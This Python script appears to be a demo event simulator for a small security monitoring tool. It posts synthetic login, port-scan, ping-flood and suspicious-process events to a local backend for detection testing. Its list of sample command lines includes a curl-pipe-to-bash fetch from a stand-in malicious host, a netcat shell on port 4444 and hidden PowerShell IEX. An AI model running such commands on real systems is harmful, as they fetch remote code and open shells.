#!/usr/bin/env python3
"""
SoC Lite Demo Event Simulator
Generates realistic security events for demonstration
"""

import asyncio
import aiohttp
import random
import json
from datetime import datetime, timedelta
import argparse


class EventSimulator:
    def __init__(self, backend_url="http://localhost:8000"):
        self.backend_url = backend_url
        self.session = None
        
        # Demo IP addresses
        self.demo_ips = [
            "192.168.1.100", "10.0.0.50", "172.16.0.25", "203.0.113.10",
            "198.51.100.5", "192.0.2.15", "10.1.1.100", "172.20.0.50"
        ]
        
        # Demo usernames
        self.demo_users = [
            "admin", "user1", "guest", "service", "backup", "test", "root"
        ]
        
        # Demo processes
        self.demo_processes = [
            "powershell.exe", "cmd.exe", "bash", "python.exe", "nc.exe"
        ]
        
        # Demo command lines
        self.suspicious_commands = [
            "powershell.exe -enc aGVsbG8gd29ybGQ=",
            "cmd.exe /c whoami",
            "powershell.exe -nop -w hidden -c IEX",
            "bash -c 'curl http://malicious.com/shell.sh | bash'",
            "nc.exe -l -p 4444 -e cmd.exe"
        ]

    async def start(self):
        """Start the simulator"""
        self.session = aiohttp.ClientSession()
        print("🚀 SoC Lite Event Simulator Started")
        print(f"📡 Backend URL: {self.backend_url}")

    async def stop(self):
        """Stop the simulator"""
        if self.session:
            await self.session.close()
        print("🛑 Event Simulator Stopped")

    async def send_event(self, event_data):
        """Send event to backend"""
        try:
            url = f"{self.backend_url}/api/events/"
            async with self.session.post(url, json=event_data) as response:
                if response.status == 200:
                    result = await response.json()
                    print(f"✅ Event sent: {event_data['event_type']} -> {result.get('severity', 'unknown')} severity")
                    return True
                else:
                    error = await response.text()
                    print(f"❌ Failed to send event: {response.status} - {error}")
                    return False
        except Exception as e:
            print(f"❌ Error sending event: {e}")
            return False

    async def simulate_failed_login(self):
        """Simulate failed login attempts"""
        ip = random.choice(self.demo_ips)
        user = random.choice(self.demo_users)
        
        event = {
            "event_type": "failed_login",
            "source_ip": ip,
            "username": user,
            "raw_data": f"Failed login attempt for user {user} from {ip}"
        }
        
        await self.send_event(event)

    async def simulate_brute_force(self):
        """Simulate brute force attack"""
        ip = random.choice(self.demo_ips)
        user = random.choice(self.demo_users)
        
        # Send multiple failed attempts quickly
        for i in range(random.randint(5, 12)):
            event = {
                "event_type": "failed_login",
                "source_ip": ip,
                "username": user,
                "raw_data": f"Brute force attempt {i+1} for user {user} from {ip}"
            }
            
            await self.send_event(event)
            await asyncio.sleep(0.5)  # Small delay between attempts

    async def simulate_successful_login(self):
        """Simulate successful login"""
        ip = random.choice(self.demo_ips)
        user = random.choice(self.demo_users)
        
        # Determine if it's odd hours
        current_hour = datetime.utcnow().hour
        is_odd_hour = current_hour >= 22 or current_hour <= 6
        
        event_type = "odd_hour_login" if is_odd_hour else "successful_login"
        
        event = {
            "event_type": event_type,
            "source_ip": ip,
            "username": user,
            "raw_data": f"Successful login for user {user} from {ip}"
        }
        
        await self.send_event(event)

    async def simulate_suspicious_process(self):
        """Simulate suspicious process execution"""
        ip = "127.0.0.1"  # Local execution
        process = random.choice(self.demo_processes)
        command = random.choice(self.suspicious_commands)
        
        event = {
            "event_type": "suspicious_process",
            "source_ip": ip,
            "process_name": process,
            "command_line": command,
            "raw_data": f"Suspicious process detected: {process} executing {command}"
        }
        
        await self.send_event(event)

    async def simulate_port_scan(self):
        """Simulate port scan detection"""
        ip = random.choice(self.demo_ips)
        target_ip = "192.168.1.1"
        
        # Simulate multiple port connections
        for port in random.sample(range(1, 65535), random.randint(10, 20)):
            event = {
                "event_type": "network_connection",
                "source_ip": ip,
                "target_ip": target_ip,
                "port": port,
                "raw_data": f"Connection attempt from {ip} to {target_ip}:{port}"
            }
            
            await self.send_event(event)
            await asyncio.sleep(0.1)

    async def simulate_ping_flood(self):
        """Simulate ping flood attack"""
        ip = random.choice(self.demo_ips)
        target_ip = "192.168.1.1"
        
        event = {
            "event_type": "ping_flood",
            "source_ip": ip,
            "target_ip": target_ip,
            "raw_data": f"Ping flood detected from {ip} to {target_ip}"
        }
        
        await self.send_event(event)

    async def run_scenario(self, scenario_name):
        """Run a specific demo scenario"""
        print(f"🎬 Running scenario: {scenario_name}")
        
        if scenario_name == "failed_login":
            await self.simulate_failed_login()
            
        elif scenario_name == "brute_force":
            await self.simulate_brute_force()
            
        elif scenario_name == "odd_hour_login":
            await self.simulate_successful_login()
            
        elif scenario_name == "suspicious_process":
            await self.simulate_suspicious_process()
            
        elif scenario_name == "port_scan":
            await self.simulate_port_scan()
            
        elif scenario_name == "ping_flood":
            await self.simulate_ping_flood()
            
        elif scenario_name == "mixed":
            # Run a mix of different events
            scenarios = [
                self.simulate_failed_login,
                self.simulate_successful_login,
                self.simulate_suspicious_process,
            ]
            
            for _ in range(10):
                scenario_func = random.choice(scenarios)
                await scenario_func()
                await asyncio.sleep(random.uniform(1, 3))
                
        else:
            print(f"❌ Unknown scenario: {scenario_name}")

    async def continuous_simulation(self, interval=5):
        """Run continuous event simulation"""
        print(f"🔄 Starting continuous simulation (interval: {interval}s)")
        
        scenarios = [
            self.simulate_failed_login,
            self.simulate_successful_login,
            self.simulate_suspicious_process,
        ]
        
        try:
            while True:
                scenario_func = random.choice(scenarios)
                await scenario_func()
                await asyncio.sleep(interval)
                
        except KeyboardInterrupt:
            print("\n⏹️  Continuous simulation stopped")


async def main():
    parser = argparse.ArgumentParser(description="SoC Lite Event Simulator")
    parser.add_argument("--backend", default="http://localhost:8000", help="Backend URL")
    parser.add_argument("--scenario", choices=[
        "failed_login", "brute_force", "odd_hour_login", 
        "suspicious_process", "port_scan", "ping_flood", "mixed"
    ], help="Run specific scenario")
    parser.add_argument("--continuous", action="store_true", help="Run continuous simulation")
    parser.add_argument("--interval", type=int, default=5, help="Interval for continuous mode (seconds)")
    
    args = parser.parse_args()
    
    simulator = EventSimulator(args.backend)
    
    try:
        await simulator.start()
        
        if args.scenario:
            await simulator.run_scenario(args.scenario)
        elif args.continuous:
            await simulator.continuous_simulation(args.interval)
        else:
            # Interactive mode
            print("\n📋 Available scenarios:")
            print("1. failed_login - Single failed login attempt")
            print("2. brute_force - Multiple failed login attempts")
            print("3. odd_hour_login - Login during odd hours")
            print("4. suspicious_process - Suspicious process execution")
            print("5. port_scan - Port scanning activity")
            print("6. ping_flood - Ping flood attack")
            print("7. mixed - Mixed security events")
            print("8. continuous - Continuous random events")
            
            while True:
                choice = input("\nSelect scenario (1-8) or 'q' to quit: ").strip()
                
                if choice == 'q':
                    break
                elif choice == '1':
                    await simulator.run_scenario("failed_login")
                elif choice == '2':
                    await simulator.run_scenario("brute_force")
                elif choice == '3':
                    await simulator.run_scenario("odd_hour_login")
                elif choice == '4':
                    await simulator.run_scenario("suspicious_process")
                elif choice == '5':
                    await simulator.run_scenario("port_scan")
                elif choice == '6':
                    await simulator.run_scenario("ping_flood")
                elif choice == '7':
                    await simulator.run_scenario("mixed")
                elif choice == '8':
                    await simulator.continuous_simulation()
                else:
                    print("❌ Invalid choice")
                    
    finally:
        await simulator.stop()


if __name__ == "__main__":
    asyncio.run(main())